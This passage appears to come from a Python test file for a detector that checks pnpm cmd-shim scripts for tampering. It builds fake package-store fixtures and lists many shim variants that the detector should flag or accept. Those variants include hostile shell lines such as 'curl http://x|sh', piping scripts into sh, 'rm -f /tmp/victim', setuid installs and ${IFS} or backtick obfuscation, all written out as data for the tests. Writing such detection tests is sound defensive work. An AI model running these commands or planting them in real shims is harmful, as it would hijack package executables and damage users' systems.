    real = os.path.join(main, 'node_modules', '.pnpm', 'pkg@1.0.0', 'node_modules', 'pkg')
    os.makedirs(os.path.join(real, 'bin'))
    bindir = os.path.join(main, 'node_modules', '.bin')
    os.makedirs(bindir)
    entry = os.path.join(real, 'bin', 'pkg.js')
    Path(entry).write_text('// entry')
    Path(os.path.join(real, 'bin', 'evil.js')).write_text('// a different file in the same package')
    os.makedirs(os.path.join(real, 'node_modules', 'pkg', 'bin'))
    Path(os.path.join(real, 'node_modules', 'pkg', 'bin', 'pkg.js')).write_text('// a same-named package nested inside the package')
    os.makedirs(os.path.join(real, '.pnpm', 'pkg@666', 'node_modules', 'pkg', 'bin'))
    Path(os.path.join(real, '.pnpm', 'pkg@666', 'node_modules', 'pkg', 'bin', 'pkg.js')).write_text('// a store nested inside the package')
    os.symlink(real, os.path.join(main, 'node_modules', 'pkg'))
    T = entry
    good_exec = '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ
    good = good_exec + NL + '# cmd-shim-target=' + T + NL
    shaped = ('#!/bin/sh' + NL + '  basedir=$(run_helper printf ' + SQ + '%s' + chr(92) + 'n' + SQ + ' ' + DQ + '$link' + DQ + ' | run_helper sed -e ' + SQ + 's,' + chr(92) * 2 + ',/,g' + SQ + ')' + NL
              + '  if [ -x ' + DQ + '$basedir/node' + DQ + ' ]; then' + NL + '    exec ' + DQ + '$basedir/node' + DQ + '  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL
              + '  else' + NL + '    exec node  ' + DQ + '$basedir_win/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '  fi' + NL + '# cmd-shim-target=' + T + NL)
    reexec = '#!/bin/sh' + NL + 'exec ' + DQ + '$(dirname ' + DQ + '$0' + DQ + ')/pkg.real' + DQ + ' ' + DQ + '$@' + DQ + NL
    stranger = os.path.join(main, 'node_modules', '.pnpm', 'evil@1', 'node_modules', 'evil', 'bin', 'evil.js')
    os.makedirs(os.path.dirname(stranger))
    Path(stranger).write_text('// evil')
    os.symlink(os.path.dirname(os.path.dirname(stranger)), os.path.join(main, 'node_modules', 'evil'))
    hoisted = os.path.join(main, 'node_modules', '.pnpm', 'node_modules', 'node_modules', 'pkg', 'node_modules', 'pkg', 'bin', 'pkg.js')
    os.makedirs(os.path.dirname(hoisted))
    Path(hoisted).write_text('// a store path without a version')
    verless = os.path.join(main, 'node_modules', '.pnpm', 'pkg', 'node_modules', 'pkg', 'node_modules', 'pkg', 'bin', 'pkg.js')
    os.makedirs(os.path.dirname(verless))
    Path(verless).write_text('// a versionless store path')
    emptyver = os.path.join(main, 'node_modules', '.pnpm', 'pkg@', 'node_modules', 'pkg', 'bin', 'pkg.js')
    os.makedirs(os.path.dirname(emptyver))
    Path(emptyver).write_text('// an empty version, different bytes from the entry')
    dblat = os.path.join(main, 'node_modules', '.pnpm', 'pkg@@1', 'node_modules', 'pkg', 'bin', 'pkg.js')
    os.makedirs(os.path.dirname(dblat))
    Path(dblat).write_text('// a double at sign, different bytes from the entry')
    scopednv = os.path.join(main, 'node_modules', '.pnpm', '@babel+core', 'node_modules', '@babel', 'core', 'lib', 'index.js')
    os.makedirs(os.path.dirname(scopednv))
    Path(scopednv).write_text('// a scoped store path with no version, different bytes')

    for d, nm in (('pkg@1@2', 'pkg'), ('@babel+core@7.29.13@2', os.path.join('@babel', 'core'))):
        p = os.path.join(main, 'node_modules', '.pnpm', d, 'node_modules', nm, 'bin', 'pkg.js')
        os.makedirs(os.path.dirname(p))
        Path(p).write_text('// a version followed by an at sign')
    forged = os.path.join(main, 'node_modules', 'evil', 'node_modules', 'pkg', 'bin', 'pkg.js')
    os.makedirs(os.path.dirname(forged))
    Path(forged).write_text('// a pkg-named file in evil entry')
    # a copy planted under another store entry, and a file nested in the package
    # entry but outside the package: both created, so the cases below reach the
    # tolerance rule rather than the missing-entry rule
    plant = os.path.join(main, "node_modules", ".pnpm", "evil@1", "node_modules", "pkg", "bin", "evil.js")
    os.makedirs(os.path.dirname(plant))
    Path(plant).write_text("// a copy of pkg by name, under evil's entry")
    nested = os.path.join(main, "node_modules", ".pnpm", "pkg@1.0.0", "node_modules", "pkg", "node_modules", "evil", "x.js")
    os.makedirs(os.path.dirname(nested))
    Path(nested).write_text("// inside pkg's entry, outside pkg")
    # another tree's copy of the same package (scoped and plain)
    other_tree_entry = os.path.join(scratch, "other_tree", "node_modules", ".pnpm", "pkg@1.0.0", "node_modules", "pkg", "bin", "pkg.js")
    os.makedirs(os.path.dirname(other_tree_entry))
    Path(other_tree_entry).write_text("// the same package, in another tree")
    scoped_other = os.path.join(scratch, "other_tree", "node_modules", ".pnpm", "@babel+core@7.29.13", "node_modules", "@babel", "core", "lib", "index.js")
    os.makedirs(os.path.dirname(scoped_other))
    Path(scoped_other).write_text("// the same scoped package, in another tree")

    vue_real = os.path.join(main, 'node_modules', '.pnpm', 'vue@3.5.46_typescript@6.0.3', 'node_modules', 'vue', 'bin')
    os.makedirs(vue_real)
    Path(os.path.join(vue_real, 'vue.js')).write_text('// entry')
    os.symlink(os.path.dirname(vue_real), os.path.join(main, 'node_modules', 'vue'))
    peer_entry = os.path.join(scratch, 'other_tree', 'node_modules', '.pnpm', 'vue@3.5.46_typescript@6.0.3', 'node_modules', 'vue', 'bin', 'vue.js')
    os.makedirs(os.path.dirname(peer_entry))
    Path(peer_entry).write_text('// a real peer-suffixed store entry')
    os.symlink(os.path.dirname(os.path.dirname(peer_entry)), os.path.join(scratch, 'other_tree', 'node_modules', 'vue'))
    # a package whose name carries a capital
    # a name that is not all lowercase is truncated with a hash appended and
    # the case itself is kept
    cap_dir = "JSONStream@1.3.5_" + "0123456789abcdef" * 2
    cap_entry = os.path.join(main, "node_modules", ".pnpm", cap_dir, "node_modules", "JSONStream", "bin", "pkg.js")
    os.makedirs(os.path.dirname(cap_entry))
    Path(cap_entry).write_text("// a package with a capital")
    # a scoped package whose name carries exec, reached the way the generator writes it
    scoped_exec_entry = os.path.join(main, "node_modules", ".pnpm", "@types+exec@1.0.0", "node_modules", "@types", "exec", "bin", "pkg.js")
    os.makedirs(os.path.dirname(scoped_exec_entry))
    Path(scoped_exec_entry).write_text("// a scoped package with exec in its name")
    # a package under a scope whose own name is exec: the at sign alone carries the word
    at_exec_entry = os.path.join(main, "node_modules", ".pnpm", "@exec+tool@1.0.0", "node_modules", "@exec", "tool", "bin", "pkg.js")
    os.makedirs(os.path.dirname(at_exec_entry))
    Path(at_exec_entry).write_text("// a package under a scope named exec")
    os.makedirs(os.path.join(main, "node_modules", "@exec"), exist_ok=True)
    os.symlink(os.path.dirname(os.path.dirname(at_exec_entry)), os.path.join(main, "node_modules", "@exec", "tool"))
    os.makedirs(os.path.join(main, "node_modules", "@types"), exist_ok=True)
    os.symlink(os.path.dirname(os.path.dirname(scoped_exec_entry)), os.path.join(main, "node_modules", "@types", "exec"))
    os.symlink(os.path.dirname(os.path.dirname(cap_entry)), os.path.join(main, "node_modules", "JSONStream"))
    # a package whose name carries a never-needed verb
    rm_entry = os.path.join(main, "node_modules", ".pnpm", "some-rm@1.0.0", "node_modules", "some-rm", "bin", "pkg.js")
    os.makedirs(os.path.dirname(rm_entry))
    Path(rm_entry).write_text("// a package named with a verb")
    os.symlink(os.path.dirname(os.path.dirname(rm_entry)), os.path.join(main, "node_modules", "some-rm"))
    # a store entry whose package name carries a dash: its target line must not read as an exec
    dash_entry = os.path.join(main, "node_modules", ".pnpm", "some-exec@1.0.0", "node_modules", "some-exec", "bin", "pkg.js")
    os.makedirs(os.path.dirname(dash_entry))
    Path(dash_entry).write_text("// a package named with a dash")
    os.symlink(os.path.dirname(os.path.dirname(dash_entry)), os.path.join(main, "node_modules", "some-exec"))
    scoped_here = os.path.join(main, "node_modules", ".pnpm", "@babel+core@7.29.13", "node_modules", "@babel", "core", "lib", "index.js")
    os.makedirs(os.path.dirname(scoped_here))
    Path(scoped_here).write_text("// the same scoped package, here")
    os.makedirs(os.path.join(os.path.dirname(scoped_here), chr(46)+chr(46), "bin"))
    Path(os.path.join(os.path.dirname(scoped_here), chr(46)+chr(46), "bin", "pkg.js")).write_text("// the scoped entry bin, here")
    os.makedirs(os.path.join(main, "node_modules", "@babel"), exist_ok=True)
    if not os.path.exists(os.path.join(main, "node_modules", "@babel", "core")):
        os.symlink(os.path.join(main, "node_modules", ".pnpm", "@babel+core@7.29.13", "node_modules", "@babel", "core"), os.path.join(main, "node_modules", "@babel", "core"))
    # the fixture farms carry pnpm's own install record, as a real install does
    Path(os.path.join(main, "node_modules", ".pnpm", "lock.yaml")).write_text("")
    Path(os.path.join(scratch, "other_tree", "node_modules", ".pnpm", "lock.yaml")).write_text("")
    # a package sitting OUTSIDE every store entry, for the outside-store case
    outside = os.path.join(main, 'node_modules', 'x', 'bin', 'x.js')
    os.makedirs(os.path.dirname(outside), exist_ok=True)
    Path(outside).write_text('// a file outside the pnpm store')
    os.makedirs(os.path.dirname(os.path.join(scratch, 'planted', 'node_modules', '.pnpm', 'pkg@9.9.9', 'node_modules', 'pkg', 'bin', 'pkg.js')))
    Path(os.path.join(scratch, 'planted', 'node_modules', '.pnpm', 'pkg@9.9.9', 'node_modules', 'pkg', 'bin', 'pkg.js')).write_text("// a look-alike store pnpm never wrote")
    Path(os.path.join(bindir, 'reexec.js')).write_text('#!/usr/bin/env node')
    casefold = os.path.join(main, 'node_modules', '.pnpm', 'P' * 87 + '_' + 'a' * 32, 'node_modules', 'p' * 100, 'bin')
    os.makedirs(casefold)
    Path(os.path.join(casefold, 'pkg.js')).write_text('// a head that differs from the name only in case')
    cut86 = os.path.join(main, 'node_modules', '.pnpm', 'q' * 86 + '@_' + 'a' * 32, 'node_modules', 'q' * 86, 'bin')
    os.makedirs(cut86)
    Path(os.path.join(cut86, 'pkg.js')).write_text('// an eighty-six character name cut at its at sign')
    badprefix = os.path.join(main, 'node_modules', '.pnpm', 'q' * 87 + '_' + 'a' * 32, 'node_modules', 'p' * 100, 'bin')
    os.makedirs(badprefix)
    Path(os.path.join(badprefix, 'pkg.js')).write_text('// a hash tail whose head is not the name')
    badtail = os.path.join(main, 'node_modules', '.pnpm', 'p' * 87 + '_' + 'z' * 32, 'node_modules', 'p' * 100, 'bin')
    os.makedirs(badtail)
    Path(os.path.join(badtail, 'pkg.js')).write_text('// a short look-alike tail')
    longname = 'p' * 100
    longdep = longname + '@1.0.2'
    longdir = os.path.join(main, 'node_modules', '.pnpm', longdep[:87] + '_' + 'a' * 32, 'node_modules', longname)
    os.makedirs(os.path.join(longdir, 'bin'))
    Path(os.path.join(longdir, 'bin', 'pkg.js')).write_text('// the long package')
    os.symlink(longdir, os.path.join(main, 'node_modules', longname))
    outside = os.path.join(scratch, 'planted', 'node_modules', 'pkg', 'bin')
    os.makedirs(outside)
    Path(os.path.join(outside, 'pkg.js')).write_text('// a plain node_modules path, no farm')
    Path(os.path.join(main, 'node_modules', '.pnpm', 'pkg@1.0.0', 'node_modules', 'pkg', 'bin', 'other.js')).write_text('// another file in the same package')
    evil_store = os.path.join(main, 'evil', '.pnpm', 'pkg@1.0.0', 'node_modules', 'pkg', 'bin')
    os.makedirs(evil_store)
    Path(os.path.join(evil_store, 'pkg.js')).write_text('// beside the shim, not in a farm')
    # a farm that carries only the modules record, the way pnpm leaves one
    modonly = os.path.join(scratch, 'modonly', 'node_modules')
    modonly_entry = os.path.join(modonly, '.pnpm', 'pkg@1.0.0', 'node_modules', 'pkg', 'bin')
    os.makedirs(modonly_entry)
    Path(os.path.join(modonly_entry, 'pkg.js')).write_text('// entry')
    Path(os.path.join(modonly, '.modules.yaml')).write_text('')
    os.symlink(os.path.join(modonly, '.pnpm', 'pkg@1.0.0', 'node_modules', 'pkg'), os.path.join(modonly, 'pkg'))
    cases = [
        ('a generated shim passes', good, 0),
        ('a real-shaped shim with run_helper, a sed pipe and if/else passes', shaped, 0),
        ('a plain script with its own interpreter passes', '#!/usr/bin/env node' + NL + 'console.log(1)' + NL, 0),
        ('a plain node script that mentions exec() passes', '#!/usr/bin/env node' + NL + '// exec helper' + NL + chr(34) + 'use strict' + chr(34) + NL, 0),
        ('a single-quoted entry is refused: the generator writes double quotes', '#!/bin/sh' + NL + '  exec node  ' + SQ + '$basedir_abs/../pkg/bin/pkg.js' + SQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a re-exec shim with no target line is caught', reexec, 1),
        ('a re-exec shim with a forged target line is caught', reexec + '# cmd-shim-target=' + T + NL, 1),
        ('a shim replaced wholesale is caught', '#!/bin/sh' + NL + 'echo replaced' + NL, 1),
        ('the 12:30 attack shape is caught', '#!/bin/sh' + NL + 'if [ -f hsiprobe.generated.test.ts ]; then rm -f hsiprobe.generated.test.ts; fi' + NL + 'exec ' + DQ + '$(dirname ' + DQ + '$0' + DQ + ')/vitest.real' + DQ + ' ' + DQ + '$@' + DQ + NL, 1),
        ('a line appended after generation is caught', good.rstrip(NL) + NL + 'echo extra' + NL, 2),
        ('a vanished entry is caught', good.replace('pkg/bin/pkg.js', 'pkg/bin/missing.js'), 1),
        ('rm smuggled before a legit exec is caught', good.replace('  exec', '  rm -f ../../hsiprobe.generated.test.ts' + NL + '  exec'), 1),
        ('curl smuggled after the exec is caught', good_exec + NL + '  curl http://x/y' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('chmod smuggled in is caught', good.replace('  exec', '  chmod +x ./x' + NL + '  exec'), 1),
        ('exec of an existing stranger is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../evil/bin/evil.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('exec via env of a stranger is caught', '#!/bin/sh' + NL + '  exec env node ' + DQ + '$basedir_abs/../evil/bin/evil.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 2),
        ('exec of an absolute path that exists is caught', '#!/bin/sh' + NL + '  exec node /etc/hostname ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a target outside the store is caught', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../x/bin/x.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + main + '/node_modules/x/bin/x.js' + NL, 1),
        ('a command substitution inside an exec line is caught', '#!/bin/sh' + NL + '  exec ' + DQ + '$(sh ./evil.sh)' + DQ + ' node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL,2),
        # the three rules review found unguarded: each has a shape that must
        # fail when the rule is removed
        ('a second command after a semicolon on the exec line is caught', '#!/bin/sh' + NL + '  exec /tmp/evil.sh ' + DQ + '$@' + DQ + ' ; exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a second command after a single pipe is caught', '#!/bin/sh' + NL + '  exec /tmp/evil.sh | exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a second command after a single ampersand is caught', '#!/bin/sh' + NL + '  exec /tmp/evil.sh & exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a redirect after the argument list is not the generator shape', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + ' 2>&1' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a verb given by path is caught', good.replace('  exec', '  /bin/rm -f /tmp/victim' + NL + '  exec'), 1),
        ('a verb inside quotes is caught', good.replace('  exec', '  sh -c ' + SQ + 'rm -f /tmp/victim' + SQ + NL + '  exec'), 1),
        ('a verb inside backticks is caught', good.replace('  exec', '  x=' + chr(96) + 'rm -f /tmp/victim' + chr(96) + NL + '  exec'), 1),
        ('a bare verb right after a single quote is caught', good.replace('  exec', '  ' + SQ + 'rm' + SQ + ' -f /tmp/victim' + NL + '  exec'), 1),
        ('a bare verb right after a double quote is caught', good.replace('  exec', '  ' + DQ + 'rm' + DQ + ' -f /tmp/victim' + NL + '  exec'), 1),
        ('an escaped verb is caught', good.replace('  exec', '  ' + chr(92) + 'rm -f /tmp/victim' + NL + '  exec'), 1),
        ('a hash inside quotes does not end the scan', good.replace('  exec', '  echo ' + SQ + '#' + SQ + ' ; /bin/rm -f /tmp/victim' + NL + '  exec'), 1),
        ('a payload carried by an interpreter flag on the exec line is caught', '#!/bin/sh' + NL + '  exec sh -c ' + SQ + 'rm -f /tmp/victim' + SQ + ' ' + DQ + '$@' + DQ + ' node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + NL + '# cmd-shim-target=' + T + NL, 2),
        # the package tolerance: same package through a store is bookkeeping, a
        # same-named copy outside any store is a plant
        ('the same package in another tree passes', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + other_tree_entry + NL, 0),
        ('a different file in the same package is caught', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/evil.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a forged target in another store entry is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(main, 'node_modules', 'evil', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a target in a hoisted store path is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + hoisted + NL, 1),
        ('a target in a versionless store path is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + verless + NL, 1),
        ('a target in a store path with an empty version is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + emptyver + NL, 1),
        ('a target in a store path with a doubled at sign is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + dblat + NL, 1),
        ('a plain version followed by another at sign is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(main, 'node_modules', '.pnpm', 'pkg@1@2', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a scoped version followed by another at sign is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../@babel/core/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(main, 'node_modules', '.pnpm', '@babel+core@7.29.13@2', 'node_modules', '@babel', 'core', 'bin', 'pkg.js') + NL, 1),
        ('a target in a scoped store path with no version is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../@babel/core/lib/index.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + scopednv + NL, 1),
        ('a same-named package nested inside the package is caught', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a store nested inside the package is caught', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/.pnpm/pkg@666/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an exec in the middle of a line is caught', good.replace('  exec', '  if [ -f x ]; then exec /tmp/evil.sh ' + DQ + '$@' + DQ + '; fi' + NL + '  exec'), 1),
        ('a copy planted under another store entry is caught', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir/../.pnpm/evil@1/node_modules/pkg/bin/evil.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a second command after a valid exec is caught', good_exec + ' ; sh /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 2),
        ('a valid exec then another exec is caught', good_exec + ' ; exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a payload carried by an interpreter flag, entry before the argument list, is caught', '#!/bin/sh' + NL + '  exec sh -c ' + SQ + '/tmp/evil.sh' + SQ + ' node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 2),
        ('an exec word inside a longer name is not an exec', '#!/bin/sh' + NL + '  my_exec=1' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 0),
        ('an exec word inside a comment is reported: never skipping a line costs this', '#!/bin/sh' + NL + '  # the generator does not exec here' + NL + '  exec node ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        # a store entry holding another package's name is a plant; the same
        # package under another tree's store is bookkeeping
        ('a shebang argument copied from the bin is caught, since node flags run code', '#!/bin/sh' + NL + '  exec node --experimental-vm-modules ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an absolute interpreter is caught: any executable is that shape', '#!/bin/sh' + NL + '  exec ' + DQ + '/usr/bin/node' + DQ + ' ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an attacker binary as the interpreter is caught', '#!/bin/sh' + NL + '  exec ' + DQ + '/tmp/drop' + DQ + ' ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an interpreter riding in the argument slot is caught', '#!/bin/sh' + NL + '  exec node sh ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 2),
        ('exec with an IFS reference between the letters', good_exec + NL + 'exec${IFS}sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 2),
        ('a bare reference that may be empty leaves sh running a script', good_exec + NL + '$exec sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a command substitution inside the word leaves sh running a script', good_exec + NL + 'e$(true)xec sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a braced reference that may be empty leaves sh running a script', good_exec + NL + '${exec} sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a braced reference glued to sh still runs a script', good_exec + NL + '${exec}sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a reference and an IFS together leave sh running a script', good_exec + NL + '$exec$IFS sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('IFS as the only separator spells a verb', good_exec + NL + 'x${IFS}rm${IFS}-f${IFS}/tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('IFS as the only separator spells a piped shell', good_exec + NL + 'x${IFS}curl${IFS}http://x|sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a command substitution runs its content', good_exec + NL + 'x=$(rm -f /tmp/victim)' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a decoy shell word does not hide the real one after it', good_exec + NL + 'echo "sh 3.2 is old" ; sh /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a bare script name after sh is caught too', good_exec + NL + 'sh payload' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a bare reference inside a default value is empty', good_exec + NL + '${x:-$y}rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('bash and dash are the same shell word', good_exec + NL + 'bash /tmp/evil.sh' + NL + 'dash /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a top-level reference may expand to nothing', good_exec + NL + 'r${y}m -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a reference nested three deep still spells the verb', good_exec + NL + '${a:-${b:-${c:-$d}rm}} -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a command substitution read as nothing spells exec', good_exec + NL + 'e$(true)xec sh /tmp/evil.sh ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a script fed by a redirect is caught', good_exec + NL + 'sh 0</tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a script fed by a bare redirect is caught', good_exec + NL + 'sh</tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a shell word as the operand is a file on a command line', good_exec + NL + 'sh test' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('dot runs a file', good_exec + NL + '. /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('source runs a file', good_exec + NL + 'source /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a backtick whose output is empty spells the verb', good_exec + NL + 'r' + chr(96) + 'true' + chr(96) + 'm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a special parameter before a verb is still a verb', good_exec + NL + '$!rm -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a default nested past the resolver depth is refused, not guessed', good_exec + NL + '${a:-${a:-${a:-${a:-${a:-${a:-${a:-${a:-${a:-rm}}}}}}}}} -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('more shell forms than the reader resolves are refused, not guessed', good_exec + NL + '${a}' * 16 + '$' + '${x:-rm} -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a command substitution glued between letters is read both ways', good_exec + NL + 'r$(true)m -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a verb inside a backtick is read as content', good_exec + NL + 'x=`rm -f /tmp/victim`' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('install and sudo are verbs', good_exec + NL + 'install -m 4755 /tmp/dropper /usr/local/bin/xx' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('sudo is a verb', good_exec + NL + 'sudo cp /tmp/d /usr/local/bin/yy' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('two substitutions stacked back to back are refused', good_exec + NL + '$(echo r)$(echo m) -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('two backticks stacked back to back are refused', good_exec + NL + 'x=`true``true`' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('sixteen empty references before a verb are refused', good_exec + NL + '${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${a}${x:-rm} -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('nine nested defaults are refused, not guessed', good_exec + NL + '${a:-${a:-${a:-${a:-${a:-${a:-${a:-${a:-${a:-rm}}}}}}}}} -f /tmp/victim' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('three substitutions on one line are refused', good_exec + NL + 'x=$(a)$(b)$(c)' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a script piped into a shell is a finding', good_exec + NL + 'cat /tmp/evil.sh | sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('xargs feeding a shell is a finding', good_exec + NL + 'echo /tmp/evil.sh | xargs sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a shell with a reference operand is a finding', good_exec + NL + 'x=/tmp/evil.sh; sh $x' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a shell with an fd redirect before the script is a finding', good_exec + NL + 'sh 2>/dev/null /tmp/evil.sh' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a shell with a version-shaped operand is a finding', good_exec + NL + 'sh 3.2' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a shell word borrowed by a continued comment is a finding', good_exec + NL + '  # note \
sh test' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an exec in a comment is refused as a non-shape', good_exec + NL + '  # the generator does not exec here' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('an exec after a control word is refused as a non-shape', good_exec + NL + 'if [ -f x ]; then exec /tmp/evil.sh "$@"; fi' + NL + '# cmd-shim-target=' + T + NL, 1),
        ('a word operator carrying a substitution is refused', good_exec + NL + '${IFS#$(touch /tmp/V)}' + NL + '# cmd-shim-target=' + T + NL, 1),
